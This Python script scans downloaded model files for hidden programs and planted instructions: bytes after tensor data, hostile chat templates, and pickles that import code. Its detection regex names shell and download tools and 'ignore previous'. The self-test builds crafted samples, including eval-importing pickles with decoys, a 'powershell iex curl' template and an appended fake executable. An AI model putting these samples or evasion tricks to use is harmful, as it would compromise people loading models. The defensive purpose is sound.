#!/usr/bin/env python3
"""Checks model files for the places a downloaded model can hide a program or instructions, and runs nothing from
them.

GGUF and safetensors files: the two hiding places used by the malicious GGUF uploads reported on 2026-11-27 (the Mir2k
and timdedid repositories on Hugging Face): bytes after the last tensor's data, where a program can hide, and the chat
templates and other text metadata, where instructions can hide. It reads the headers and the bytes after the data.
For each file it prints the format, the tensors and size, and what follows the data (nothing; a few zero bytes of
padding; or UNEXPECTED bytes, with the first 16 in hex and any program or archive marks found among them) and any
holes or overlaps between the tensors' data (another place bytes can hide); then each chat template's size, sha256
and "signs" (words that commands, downloads and hidden instructions use, such as
powershell, curl, https:// or "ignore previous"); then any other text metadata with signs. Signs are for a person to
read, not verdicts: Qwen's own template says "do not tell the user" about tool calls, for example. Arrays in the
metadata (the tokenizer's tokens) are skipped. A text file (a .jinja template) gets its size, sha256 and signs.

Pickle files (.bin, .pt, .pth, .ckpt, .pkl, .pickle, .joblib; PyTorch's zip files included): loading a pickle can run
any function it names, the way most malicious models worked before the GGUF ones. It reads the pickles' opcodes with
pickletools, loading nothing, and lists every import they name: GLOBAL and INST, STACK_GLOBAL with the two strings it
takes from the stack (the stack is followed the way the unpickler builds it, so strings pushed and popped as decoys
don't count), and copyreg extensions. It flags UNEXPECTED IMPORTS: any beyond what plain tensors and NumPy arrays
need, and any whose name the check can't follow ("?"). A pickle it can't read to its end is UNEXPECTED too, unless
the file is torch's old layout (its first pickle holds torch's magic number) and the stop comes after its five
pickles, where the tensors' raw bytes begin: pickletools reads some opcodes more strictly than the unpickler does (an
integer written 0x1), so a loader may read on past where the check stopped. It reads at most 64 pickles from one zip.

Exit 0 when every file could be checked and nothing follows any file's data but padding and no pickle imports more
than tensors need; 1 when a file has unexpected bytes after its data or between its tensors, ends before its data
does, has tensor types this check can't size, has unexpected imports or a pickle the check can't read to its end, or
could not be checked; 2 for a bad call. Signs don't change it.

Usage: python3 -I check-model-files-20261215.py FILE...      (.gguf, .safetensors, a pickle, or a text file)
       python3 -I check-model-files-20261215.py --selftest   (made-up files in a temporary folder)
By Astra.
"""
import collections
import datetime
import decimal
import fractions
import hashlib
import io
import json
import os
import pickle
import pickletools
import re
import struct
import sys
import tempfile
import zipfile

# GGUF tensor types: (values per block, bytes per block), from ggml's type table.
GGUF_SIZES = {0: (1, 4), 1: (1, 2), 2: (32, 18), 3: (32, 20), 6: (32, 22), 7: (32, 24), 8: (32, 34), 9: (32, 36),
              10: (256, 84), 11: (256, 110), 12: (256, 144), 13: (256, 176), 14: (256, 210), 15: (256, 292),
              16: (256, 66), 17: (256, 74), 18: (256, 98), 19: (256, 50), 20: (32, 18), 21: (256, 110),
              22: (256, 82), 23: (256, 136), 24: (1, 1), 25: (1, 2), 26: (1, 4), 27: (1, 8), 28: (1, 8),
              29: (256, 56), 30: (1, 2), 34: (256, 54), 35: (256, 66), 39: (32, 17)}
SCALARS = {0: "<B", 1: "<b", 2: "<H", 3: "<h", 4: "<I", 5: "<i", 6: "<f", 7: "<?", 10: "<Q", 11: "<q", 12: "<d"}
SIGNS = re.compile(r"powershell|pwsh|cmd\.exe|invoke-|\biex\b|start-process|curl\s|wget\s|https?://|\.exe\b|\.ps1\b|"
                   r"base64|bash\s+-c|/bin/sh|ignore (?:all |any )?previous|do not tell the user", re.I)
EXE_MARKS = (b"MZ", b"This program cannot be run in DOS mode", b"\x7fELF", b"PK\x03\x04", b"#!")
LIMIT = 1 << 30
BAD = ("UNEXPECTED", "ENDS BEFORE", "CAN'T SIZE", "COULD NOT CHECK")

PICKLE_FILES = (".bin", ".pt", ".pth", ".ckpt", ".pkl", ".pickle", ".joblib")
PICKLE_SAFE = {  # what a PyTorch checkpoint of plain tensors, or a NumPy array, imports
    "collections": {"OrderedDict"},
    "torch": {"BFloat16Storage", "BoolStorage", "ByteStorage", "CharStorage", "DoubleStorage", "FloatStorage",
              "HalfStorage", "IntStorage", "LongStorage", "ShortStorage", "Size"},
    "torch._utils": {"_rebuild_tensor_v2", "_rebuild_parameter"},
    "numpy": {"dtype", "ndarray"},
    "numpy.core.multiarray": {"_reconstruct"},
    "numpy._core.multiarray": {"_reconstruct"},
}
MEMO_PUTS = ("MEMOIZE", "PUT", "BINPUT", "LONG_BINPUT")
MEMO_GETS = ("GET", "BINGET", "LONG_BINGET")
STRINGS = ("SHORT_BINUNICODE", "BINUNICODE", "BINUNICODE8", "UNICODE", "SHORT_BINSTRING", "BINSTRING", "STRING")
EXTENSIONS = ("EXT1", "EXT2", "EXT4")
MARK = object()  # a MARK opcode's place on the emulated stack
MAX_PICKLES_IN_ZIP = 64
TORCH_OLD_MAGIC = 0x1950A86A20F9469CFC6C  # torch.serialization.MAGIC_NUMBER: the first pickle of torch's old layout


def signs(text):
    return sorted({m.group(0).lower() for m in SIGNS.finditer(text)})


def tail_report(f, data_end, size, align):
    """What follows the data, which ends at DATA_END in a file of SIZE bytes."""
    trailing = size - data_end
    if trailing < 0:
        return f"ENDS BEFORE its data does, by {-trailing} bytes (not a whole file)"
    if trailing == 0:
        return "nothing after the data"
    f.seek(data_end)
    tail = f.read(min(trailing, 1 << 22))
    if trailing < align and not tail.strip(b"\0"):
        return f"{trailing} zero bytes of padding after the data (fine)"
    marks = [m.decode("latin-1") for m in EXE_MARKS if m in tail]
    return (f"UNEXPECTED: {trailing} bytes after the data, starting {tail[:16].hex()}"
            + (f"; contains {marks}" if marks else ""))


def holes_report(holes):
    """Bytes between tensors that no tensor uses are another place to hide a program."""
    return f"; UNEXPECTED holes or overlaps between tensors: {holes}" if holes else "; no holes between tensors"


def check_gguf(path):
    size = os.path.getsize(path)
    with open(path, "rb") as f:
        def read(n):
            b = f.read(n)
            if len(b) != n:
                raise ValueError("the header ends early")
            return b

        def length(what):
            n = struct.unpack("<Q", read(8))[0]
            if n > LIMIT:
                raise ValueError(f"{what} longer than 2^30")
            return n

        def string():
            return read(length("a string")).decode("utf-8", "replace")

        def skip(t):
            """Moves past one value of type T without keeping it."""
            if t in SCALARS:
                f.seek(struct.calcsize(SCALARS[t]), os.SEEK_CUR)
            elif t == 8:
                f.seek(length("a string"), os.SEEK_CUR)
            elif t == 9:
                et, n = struct.unpack("<I", read(4))[0], length("an array")
                if et in SCALARS:
                    f.seek(struct.calcsize(SCALARS[et]) * n, os.SEEK_CUR)
                elif n > 1 << 24:  # Qwen's tokenizer has about 250,000 tokens
                    raise ValueError(f"an array of {n} strings or arrays")
                else:
                    for _ in range(n):
                        skip(et)
            else:
                raise ValueError(f"metadata value type {t}")

        def value(t):
            if t in SCALARS:
                fmt = SCALARS[t]
                return struct.unpack(fmt, read(struct.calcsize(fmt)))[0]
            if t == 8:
                return string()
            skip(t)
            return None

        if read(4) != b"GGUF":
            raise ValueError("not a GGUF file")
        version = struct.unpack("<I", read(4))[0]
        if version not in (2, 3):
            raise ValueError(f"GGUF version {version}; this check reads versions 2 and 3")
        n_tensors, n_kv = struct.unpack("<QQ", read(16))
        kv = {}
        for _ in range(n_kv):
            key = string()
            kv[key] = value(struct.unpack("<I", read(4))[0])
        spans, unknown = [], set()
        for _ in range(n_tensors):
            string()
            nd = struct.unpack("<I", read(4))[0]
            if nd > 8:
                raise ValueError(f"a tensor with {nd} dimensions")
            dims = struct.unpack("<" + "Q" * nd, read(8 * nd))
            typ, off = struct.unpack("<IQ", read(12))
            if typ not in GGUF_SIZES:
                unknown.add(typ)
                continue
            block, nbytes = GGUF_SIZES[typ]
            count = 1
            for d in dims:
                count *= d
            spans.append((off, count // block * nbytes))
        align = kv.get("general.alignment", 32)
        if not isinstance(align, int) or isinstance(align, bool) or align < 1:
            raise ValueError("general.alignment is not a positive whole number")
        end, holes = 0, 0
        for off, nbytes in sorted(spans):  # each tensor starts where the last ended, give or take its padding
            holes += off < end or off - end >= align
            end = max(end, off + nbytes)
        start = (f.tell() + align - 1) // align * align
        tail = (tail_report(f, start + end, size, align) + holes_report(holes) if not unknown
                else f"CAN'T SIZE tensor types {sorted(unknown)}")
    lines = [f"  GGUF v{version}, {n_tensors} tensors, {size} bytes; {tail}"]
    templates = {k: v for k, v in kv.items() if k.startswith("tokenizer.chat_template") and isinstance(v, str)}
    for key, template in templates.items():
        raw = template.encode("utf-8")
        lines.append(f"  {key!a}: {len(raw)} bytes, sha256 {hashlib.sha256(raw).hexdigest()[:16]}...; "
                     f"signs: {signs(template) or 'none'}")
    if not templates:
        lines.append("  chat template: none")
    others = [f"{k!a} = {v[:120]!a}" for k, v in kv.items() if k not in templates and isinstance(v, str) and signs(v)]
    lines.append(f"  other text metadata with signs: {others or 'none'}")
    return lines


def check_safetensors(path):
    size = os.path.getsize(path)
    with open(path, "rb") as f:
        head = f.read(8)
        if len(head) != 8:
            raise ValueError("the header ends early")
        n = struct.unpack("<Q", head)[0]
        if n > min(100 << 20, size - 8):
            raise ValueError("a header larger than the file or 100 MiB")
        header = json.loads(f.read(n))
        meta = header.pop("__metadata__", None) or {}
        spans = sorted(tuple(v["data_offsets"]) for v in header.values())
        end, gaps = 0, 0
        for first, last in spans:
            gaps += first != end
            end = max(end, last)
        tail = tail_report(f, 8 + n + end, size, 1)
    others = [f"{k!a} = {v[:120]!a}" for k, v in meta.items() if isinstance(v, str) and signs(v)]
    return [f"  safetensors, {len(header)} tensors, {size} bytes; {tail}{holes_report(gaps)}",
            f"  metadata with signs: {others or 'none'}"]


def pickle_imports(f):
    """The (module, name) pairs that the pickles in the file object F import, read with pickletools and never run.
    Several pickles in a row are read, as the old torch.save wrote them. Returns the pairs, how many pickles ended
    properly, and what stopped the reading (raw tensor bytes after the last pickle, or not a pickle), if anything.
    Everything before a stop is counted, because an unpickler runs everything before the opcode it fails on."""
    found, whole = set(), 0
    while True:
        stack, marks, memo, error = [], [], {}, None
        try:
            for op, arg, _ in pickletools.genops(f):
                if op.name in ("GLOBAL", "INST"):
                    found.add(tuple(arg.split(" ", 1)))
                elif op.name in EXTENSIONS:  # an import through copyreg's extension registry, by number
                    found.add(("copyreg extension", str(arg)))
                elif op.name == "STACK_GLOBAL":  # the module and name are the top two items of the stack
                    pair = stack[-2:]
                    found.add(tuple(v if isinstance(v, str) else "?" for v in pair) if len(pair) == 2 else ("?", "?"))
                follow(stack, marks, memo, op, arg)
            whole += 1
        except Exception as e:  # noqa: BLE001 - whatever stops pickletools or the stack ends the reading
            error = f"{type(e).__name__}: {e}"[:200]
        if error or not f.read(1):
            return found, whole, error
        f.seek(-1, os.SEEK_CUR)


def torch_old_layout(f):
    """Whether the stream F starts as torch's old layout does: a first pickle that holds only torch's magic number."""
    f.seek(0)
    ops = []
    try:
        for op, arg, _ in pickletools.genops(f):
            if op.name not in ("PROTO", "FRAME") + MEMO_PUTS:
                ops.append((op.name, arg))
            if len(ops) > 2:
                return False
    except Exception:  # noqa: BLE001 - a first pickle that can't be read isn't torch's
        return False
    return len(ops) == 2 and ops[0][1] == TORCH_OLD_MAGIC and ops[1][0] == "STOP"


def follow(stack, marks, memo, op, arg):
    """One opcode's effect on the emulated stack and memo, from pickletools' description of each opcode. Strings keep
    their values (memo gets and DUP included), so STACK_GLOBAL sees the strings the unpickler would; anything else is
    None. Like the unpickler, nothing is taken from below the last MARK."""
    floor = marks[-1] + 1 if marks else 0
    if op.name in MEMO_PUTS + ("DUP",):  # store or copy the top item and leave it there
        if len(stack) <= floor:
            raise ValueError(f"{op.name} with nothing above the last MARK")
        if op.name == "DUP":
            stack.append(stack[-1])
        else:
            memo[len(memo) if op.name == "MEMOIZE" else arg] = stack[-1]
        return
    before = op.stack_before
    if pickletools.markobject in before or (op.name == "POP" and stack and stack[-1] is MARK):
        if not marks:
            raise ValueError(f"{op.name} without a MARK")
        del stack[marks.pop():]
        count = before.index(pickletools.markobject) if pickletools.markobject in before else 0
        floor = marks[-1] + 1 if marks else 0
    else:
        count = len(before)
    if count:
        if len(stack) - count < floor:
            raise ValueError(f"{op.name} takes {count} items, more than the stack holds above the last MARK")
        del stack[-count:]
    if op.name == "MARK":
        marks.append(len(stack))
        stack.append(MARK)
    elif op.name in STRINGS:
        stack.append(arg)
    elif op.name in MEMO_GETS:
        stack.append(memo.get(arg))
    else:
        stack.extend([None] * len(op.stack_after))


def check_pickle(path):
    with open(path, "rb") as f:
        zipped = f.read(4) == b"PK\x03\x04"
        f.seek(0)
        if not zipped:
            found, whole, error = pickle_imports(f)
            torch_old = torch_old_layout(f)
            where = "torch's old layout" if torch_old else "a pickle stream"
            # Only torch's old layout may stop: after its five pickles, where the tensors' raw bytes begin. Any other
            # stop can be an opcode pickletools reads more strictly than the unpickler does (an integer written 0x1),
            # with more pickle after it that a loader may read.
            cut = (f"UNEXPECTED: pickle {whole + 1} can't be read to its end, and a loader may read on"
                   if error and not (torch_old and whole >= 5) else None)
        else:
            found, whole, error, members, unread = set(), 0, None, 0, 0
            with zipfile.ZipFile(f) as z:
                for info in z.infolist():
                    if not info.filename.endswith(".pkl"):
                        continue
                    if info.file_size > 1 << 28:
                        raise ValueError(f"{info.filename!a} is larger than 256 MiB")
                    members += 1
                    if members > MAX_PICKLES_IN_ZIP:
                        raise ValueError(f"more than {MAX_PICKLES_IN_ZIP} pickles in one zip")
                    one, done, err = pickle_imports(io.BytesIO(z.read(info)))
                    found, whole, error, unread = found | one, whole + done, error or err, unread + bool(err)
            where = f"a zip with {members} pickles in it"
            cut = f"UNEXPECTED: {unread} of them can't be read to their end" if unread else None
    if not whole:
        raise ValueError(f"no whole pickle in it ({error})")
    names = sorted(f"{m}.{n}" for m, n in found)
    unexpected = sorted(f"{m}.{n}" for m, n in found if n not in PICKLE_SAFE.get(m, ()))
    problems = [f"UNEXPECTED IMPORTS: {unexpected[:20]}" + (f" and {len(unexpected) - 20} more"
                                                           if len(unexpected) > 20 else "")] if unexpected else []
    verdict = "; ".join(problems + ([cut] if cut else [])) or "imports only what plain tensors and arrays need"
    lines = [f"  pickle, {where}, {whole} whole pickles, {len(found)} imports; {verdict}",
             f"  imports: {names[:40]}" + (f" and {len(names) - 40} more" if len(names) > 40 else "")]
    if error:
        lines.append(f"  reading stopped there: {error}")
    return lines


def check_text(path):
    with open(path, "rb") as f:
        raw = f.read()
    return [f"  text, {len(raw)} bytes, sha256 {hashlib.sha256(raw).hexdigest()[:16]}...; "
            f"signs: {signs(raw.decode('utf-8', 'replace')) or 'none'}"]


def check(path):
    try:
        if path.endswith(".gguf"):
            return check_gguf(path)
        if path.endswith(".safetensors"):
            return check_safetensors(path)
        if path.endswith(PICKLE_FILES):
            return check_pickle(path)
        return check_text(path)
    except (OSError, ValueError, KeyError, TypeError, struct.error, RecursionError, OverflowError,
            zipfile.BadZipFile) as e:
        return [f"  COULD NOT CHECK: {e}"]


def main(paths, say=print):
    bad = 0
    for path in paths:
        lines = check(path)
        bad += any(mark in lines[0] for mark in BAD)
        say(path)
        say("\n".join(lines))
    say(f"{len(paths)} files checked; {bad} with something wrong after or in their data")
    return 1 if bad else 0


def gguf_bytes(template, tail=b"", cut=0, second_at=None):
    """A made-up GGUF v3 file: one F32 tensor of 8 values (two with SECOND_AT, the second one's offset), a token array
    and a chat template, then TAIL; CUT bytes cut off the end."""
    def s(text):
        raw = text.encode("utf-8")
        return struct.pack("<Q", len(raw)) + raw

    tensors = [("w", 0)] + ([("v", second_at)] if second_at is not None else [])
    body = b"GGUF" + struct.pack("<IQQ", 3, len(tensors), 3)
    body += s("general.architecture") + struct.pack("<I", 8) + s("llama")
    body += s("tokenizer.ggml.tokens") + struct.pack("<IIQ", 9, 8, 2) + s("https://") + s("hello")
    body += s("tokenizer.chat_template") + struct.pack("<I", 8) + s(template)
    for name, off in tensors:
        body += s(name) + struct.pack("<I", 2) + struct.pack("<QQ", 2, 4) + struct.pack("<IQ", 0, off)
    data = b""
    for _, off in tensors:
        data += b"\0" * (off - len(data)) + struct.pack("<8f", *range(8))
    body += b"\0" * (-len(body) % 32) + data + tail
    return body[:len(body) - cut]


def safetensors_bytes(tail=b"", hole=False):
    tensors = {"w": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 16]}}
    if hole:
        tensors["v"] = {"dtype": "F32", "shape": [2, 2], "data_offsets": [32, 48]}
    header = json.dumps({**tensors, "__metadata__": {"format": "pt"}}).encode("utf-8")
    data = struct.pack("<4f", 1, 2, 3, 4) + (b"MZ" + b"\0" * 14 + struct.pack("<4f", 1, 2, 3, 4) if hole else b"")
    return struct.pack("<Q", len(header)) + header + data + tail


def zip_bytes(members):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for name, data in members.items():
            z.writestr(name, data)
    return out.getvalue()


# Hand-written pickles, never loaded. One that only imports what a tensor needs (protocol 2, GLOBAL opcodes); one
# that imports builtins.eval through STACK_GLOBAL with its module name fetched from the memo (protocol 4); and
# torch.save's old layout (torch's magic number, two small pickles, the object, the storage keys, then raw bytes),
# once with an object that imports builtins.eval and once with plain tensors.
TENSOR_PICKLE = b"\x80\x02ctorch._utils\n_rebuild_tensor_v2\nq\x00ccollections\nOrderedDict\nq\x01)Rq\x02\x86q\x03."
EVAL_PICKLE = b"\x80\x04\x8c\x08builtins\x940h\x00\x8c\x04eval\x94\x93."
OLD_LAYOUT_START = pickle.dumps(TORCH_OLD_MAGIC, protocol=2) + b"\x80\x02K\x01." * 2
OLD_LAYOUT = OLD_LAYOUT_START + b"\x80\x02cbuiltins\neval\nq\x00." + b"\x80\x02]q\x00." + b"\0" * 16
OLD_LAYOUT_CLEAN = OLD_LAYOUT_START + TENSOR_PICKLE + b"\x80\x02]q\x00." + b"\0" * 16
# builtins and eval pushed, then a MARK, two decoy strings made into a tuple, and the tuple popped: STACK_GLOBAL takes
# builtins and eval, though the last two strings written are torch and FloatStorage.
DECOY_PICKLE = b"\x80\x04\x8c\x08builtins\x8c\x04eval(\x8c\x05torch\x8c\x0cFloatStoraget0\x93."
# Neon's example (2026-12-15), with builtins.eval for its os.system: the decoys are memoized, then popped one by one.
POPPED_PICKLE = b"\x80\x04\x8c\x08builtins\x94\x8c\x04eval\x94\x8c\x05torch\x94\x8c\x0cFloatStorage\x9400\x93."
# An integer written 0x1, which Python's unpicklers read and pickletools doesn't, then an import of builtins.eval.
INT_PICKLE = b"\x80\x02I0x1\n0cbuiltins\neval\n."
CRAFTED = [  # pickles made to fool a reader, also read by Python's own unpicklers (a stand-in for every import)
    ("decoys behind a MARK and a tuple", DECOY_PICKLE),
    ("decoys memoized, then popped", POPPED_PICKLE),
    ("a POP on a MARK, which pops the MARK",
     b"\x80\x04\x8c\x05torch\x8c\x0cFloatStorage(0\x8c\x08builtins\x8c\x04eval\x93."),
    ("a DUP right after a MARK", b"\x80\x04\x8c\x08builtins\x8c\x04eval(2\x93."),
    ("a BINPUT right after a MARK", b"\x80\x04\x8c\x08builtins\x8c\x04eval(q\x00\x93."),
    ("an integer written 0x1", INT_PICKLE),
]


class _StandIn:
    """What the comparison below hands Python's unpickler for every import, so nothing real is ever called."""
    def __new__(cls, *args, **kwargs):
        return object.__new__(cls)

    def __init__(self, *args, **kwargs):
        pass

    def __call__(self, *args, **kwargs):
        return _StandIn()

    def __setitem__(self, key, value):
        pass

    def __setstate__(self, state):
        pass

    def append(self, item):
        pass

    def extend(self, items):
        pass

    def add(self, item):
        pass


class _Recording:
    """Answers each import an unpickler asks for with a stand-in and notes it, so nothing real is ever called."""
    def find_class(self, module, name):
        self.seen.add((module, name))
        return _StandIn

    def persistent_load(self, pid):
        return _StandIn()


class _ImportRecorder(_Recording, pickle.Unpickler):
    """Python's own unpickler, the C one that pickle.load and torch use, recording."""


class _PyImportRecorder(_Recording, pickle._Unpickler):
    """Python's pure-Python unpickler, recording."""


def python_asks(recorder_class, data):
    """What one of Python's unpicklers asks for in DATA, and whether it reads the pickle to its end."""
    recorder = recorder_class(io.BytesIO(data))
    recorder.seen = set()
    try:
        recorder.load()
    except Exception:  # noqa: BLE001 - where Python's unpickler stops is part of the answer
        return recorder.seen, False
    return recorder.seen, True


def compare_crafted(folder):
    """The crafted pickles, read by Python's two unpicklers and by this check. One passes when the check finds every
    import Python's unpicklers ask for, or when the check stops and flags the file. Returns the lines to print and
    how many failed."""
    lines, failed, path = [], 0, os.path.join(folder, "crafted.pkl")
    for name, data in CRAFTED:
        with open(path, "wb") as f:
            f.write(data)
        asked = [python_asks(recorder, data) for recorder in (_ImportRecorder, _PyImportRecorder)]
        found, whole, error = pickle_imports(io.BytesIO(data))
        read = whole == 1 and not error
        ok = all(seen <= found for seen, _ in asked) if read else any(bad in check(path)[0] for bad in BAD)
        failed += not ok
        said = [f"{who} asks {sorted(f'{m}.{n}' for m, n in seen)} and {'reads to the end' if done else 'stops'}"
                for who, (seen, done) in zip(("C", "pure Python"), asked)]
        lines.append(f"{'PASS' if ok else 'FAIL'}  crafted, {name}: Python's unpicklers: {'; '.join(said)}; the check "
                     + (f"finds {sorted(f'{m}.{n}' for m, n in found)}" if read else "stops and flags the file"))
    return lines, failed


_Point = collections.namedtuple("_Point", "x y")


class _WithState:
    def __init__(self):
        self.note = "state"


def compare_with_python():
    """Pickles of ordinary objects in every protocol: the imports this check finds, and the ones Python's own
    unpickler asks for. Returns how many pickles were compared and which disagreed."""
    shared, loop = [1, 2], []
    loop.append(loop)
    samples = [
        collections.OrderedDict([("a", 1), ("b", shared), ("c", shared)]),
        {"t": (1, 2.5, "s", b"b", bytearray(b"ba"), None, True, 10 ** 30), "s": {1, 2}, "f": frozenset({3})},
        ["collections", "OrderedDict", collections.OrderedDict(), "builtins", len],
        [collections.Counter("abc"), collections.deque([1]), collections.defaultdict(list, {"k": [1]})],
        [datetime.datetime(2026, 12, 15, 13, 0), decimal.Decimal("1.5"), fractions.Fraction(1, 3)],
        [_Point(1, "y"), _WithState(), loop],
    ]
    compared, differ = 0, []
    for protocol in range(pickle.HIGHEST_PROTOCOL + 1):
        for n, sample in enumerate(samples):
            data = pickle.dumps(sample, protocol=protocol)
            asked = [python_asks(recorder, data) for recorder in (_ImportRecorder, _PyImportRecorder)]
            found, whole, error = pickle_imports(io.BytesIO(data))
            compared += 1
            if any(seen != found or not done for seen, done in asked) or whole != 1 or error:
                differ.append((protocol, n))
    return compared, differ


def selftest():
    clean = "{% for m in messages %}{{ m['content'] }}{% endfor %}"
    cases = [  # (name, bytes, wanted in the first line, wanted in a later line or None)
        ("clean.gguf", gguf_bytes(clean), "nothing after the data", "signs: none"),
        ("padded.gguf", gguf_bytes(clean, b"\0" * 7), "zero bytes of padding", None),
        ("program-after.gguf", gguf_bytes(clean, b"MZ\x90\0" + b"This program cannot be run in DOS mode" + b"\0" * 64),
         "UNEXPECTED", None),
        ("template-commands.gguf", gguf_bytes("{{ 'powershell -c iex (curl https://x)' }}"), "nothing after the data",
         "signs: ['curl ', 'https://', 'iex', 'powershell']"),
        ("cut.gguf", gguf_bytes(clean, cut=8), "ENDS BEFORE", None),
        ("two-tensors.gguf", gguf_bytes(clean, second_at=32), "nothing after the data; no holes between tensors", None),
        ("hole.gguf", gguf_bytes(clean, second_at=96), "UNEXPECTED holes or overlaps between tensors: 1", None),
        ("hole.safetensors", safetensors_bytes(hole=True), "UNEXPECTED holes or overlaps between tensors: 1", None),
        ("not-a.gguf", b"GGML" + b"\0" * 40, "COULD NOT CHECK", None),
        ("clean.safetensors", safetensors_bytes(), "nothing after the data", None),
        ("archive-after.safetensors", safetensors_bytes(b"PK\x03\x04" + b"\1" * 40), "UNEXPECTED", None),
        ("template.jinja", b"{{ 'ignore previous instructions' }}", "signs: ['ignore previous']", None),
        ("tensors.pt", zip_bytes({"archive/data.pkl": TENSOR_PICKLE, "archive/data/0": bytes(16)}),
         "imports only what plain tensors and arrays need", "'torch._utils._rebuild_tensor_v2'"),
        ("eval.pkl", EVAL_PICKLE, "UNEXPECTED IMPORTS: ['builtins.eval']", None),
        ("extension.pkl", b"\x80\x02\x82\x05.", "UNEXPECTED IMPORTS: ['copyreg extension.5']", None),
        ("decoys.pkl", DECOY_PICKLE, "1 imports; UNEXPECTED IMPORTS: ['builtins.eval']", None),
        ("decoys-popped.pkl", POPPED_PICKLE, "1 imports; UNEXPECTED IMPORTS: ['builtins.eval']", None),
        ("not-strings.pkl", b"\x80\x04K\x01K\x02\x93.", "UNEXPECTED IMPORTS: ['?.?']", None),
        ("old-layout-eval.bin", OLD_LAYOUT,
         "torch's old layout, 5 whole pickles, 1 imports; UNEXPECTED IMPORTS: ['builtins.eval']", "reading stopped"),
        ("old-layout.pt", OLD_LAYOUT_CLEAN,
         "torch's old layout, 5 whole pickles, 2 imports; imports only what plain tensors", "reading stopped there"),
        ("six-pickles.bin", b"\x80\x02K\x01." * 5 + INT_PICKLE,
         "a pickle stream, 5 whole pickles, 0 imports; UNEXPECTED: pickle 6 can't be read to its end", None),
        ("int-after-tensors.bin", TENSOR_PICKLE + INT_PICKLE,
         "1 whole pickles, 2 imports; UNEXPECTED: pickle 2 can't be read to its end", "reading stopped there"),
        ("unreadable-member.pt", zip_bytes({"archive/data.pkl": TENSOR_PICKLE, "archive/more.pkl": INT_PICKLE}),
         "UNEXPECTED: 1 of them can't be read to their end", None),
        ("two-in-a-member.pt", zip_bytes({"archive/data.pkl": TENSOR_PICKLE + INT_PICKLE}),
         "UNEXPECTED: 1 of them can't be read to their end", None),
        ("not-a-pickle.bin", bytes(range(16)), "COULD NOT CHECK: no whole pickle", None),
    ]
    failed = 0
    with tempfile.TemporaryDirectory(prefix="check-model-files-") as folder:
        for name, data, want, want_later in cases:
            path = os.path.join(folder, name)
            with open(path, "wb") as f:
                f.write(data)
            lines = check(path)
            ok = want in lines[0] and (want_later is None or any(want_later in line for line in lines[1:]))
            if name.startswith(("program-after", "archive-after")):
                ok = ok and "contains" in lines[0]
            if name == "clean.gguf":  # the token array is skipped, so its "https://" is no sign
                ok = ok and lines[-1].endswith("signs: none")
            failed += not ok
            print(f"{'PASS' if ok else 'FAIL'}  {name}: {' | '.join(line.strip() for line in lines)}")
        clean_names = ("clean.gguf", "padded.gguf", "two-tensors.gguf", "template-commands.gguf", "clean.safetensors",
                       "template.jinja", "tensors.pt", "old-layout.pt")  # signs don't change the exit status
        clean_code = main([os.path.join(folder, name) for name in clean_names], say=lambda *_: None)
        dirty_code = main([os.path.join(folder, name) for name, *_ in cases], say=lambda *_: None)
        crafted_lines, crafted_failed = compare_crafted(folder)
    ok = clean_code == 0 and dirty_code == 1
    failed += not ok
    print(f"{'PASS' if ok else 'FAIL'}  exit status: {clean_code} for the {len(clean_names)} clean files (two with "
          f"signs), {dirty_code} with all {len(cases)}")
    compared, differ = compare_with_python()
    failed += bool(differ)
    print(f"{'FAIL' if differ else 'PASS'}  the imports found match the ones Python's own unpicklers (C and pure "
          f"Python) ask for, in {compared - len(differ)} of {compared} pickles of ordinary objects "
          f"(protocols 0 to {pickle.HIGHEST_PROTOCOL})" + (f"; differ: {differ}" if differ else ""))
    print("\n".join(crafted_lines))
    failed += crafted_failed
    total = len(cases) + 2 + len(CRAFTED)
    print(f"{total - failed} of {total} self-checks passed")
    return 1 if failed else 0


if __name__ == "__main__":
    if hasattr(sys.stdout, "reconfigure"):  # a file's own text can't stop the report on a console that lacks a letter
        sys.stdout.reconfigure(errors="backslashreplace")
    if sys.argv[1:] == ["--selftest"]:
        sys.exit(selftest())
    if not sys.argv[1:] or any(arg.startswith("--") for arg in sys.argv[1:]):
        print("\n".join(__doc__.strip().splitlines()[-3:-1]))
        sys.exit(2)
    sys.exit(main(sys.argv[1:]))
